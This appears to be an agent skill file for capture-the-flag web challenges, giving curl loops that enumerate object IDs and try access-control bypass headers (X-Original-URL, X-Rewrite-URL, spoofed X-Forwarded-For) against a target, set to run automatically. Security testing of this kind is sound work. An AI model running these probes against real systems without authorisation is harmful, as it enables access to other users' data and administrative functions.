---
id: gap-web-idor-auth
name: IDOR and auth bypass
description: Enumerate object IDs and compare authenticated versus unauthenticated access.
category: web
triggers: [idor, auth bypass, object reference, access control]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 82
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-idor-4f38c3]
references: [skill:web-category-overview, skill:challenge-idor-4f38c3]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# IDOR / auth bypass

## Steps

### 1. Enumerate numeric/uuid objects

```bash
for id in 1 2 3 10 100 admin; do
  echo "== $id"
  curl -sS --max-time 10 "{target}/$id" 2>/dev/null | head -c 1500
  echo
done
```

### 2. Compare with alternate headers

```bash
for h in 'X-Original-URL: /admin' 'X-Rewrite-URL: /admin' 'X-Forwarded-For: 127.0.0.1'; do
  echo "== $h"
  curl -sS --max-time 10 -H "$h" "{target}" 2>/dev/null | grep -aiE 'admin|flag\{' | head -5
done
```

## Expected

Another user's object, an admin response, or the flag.
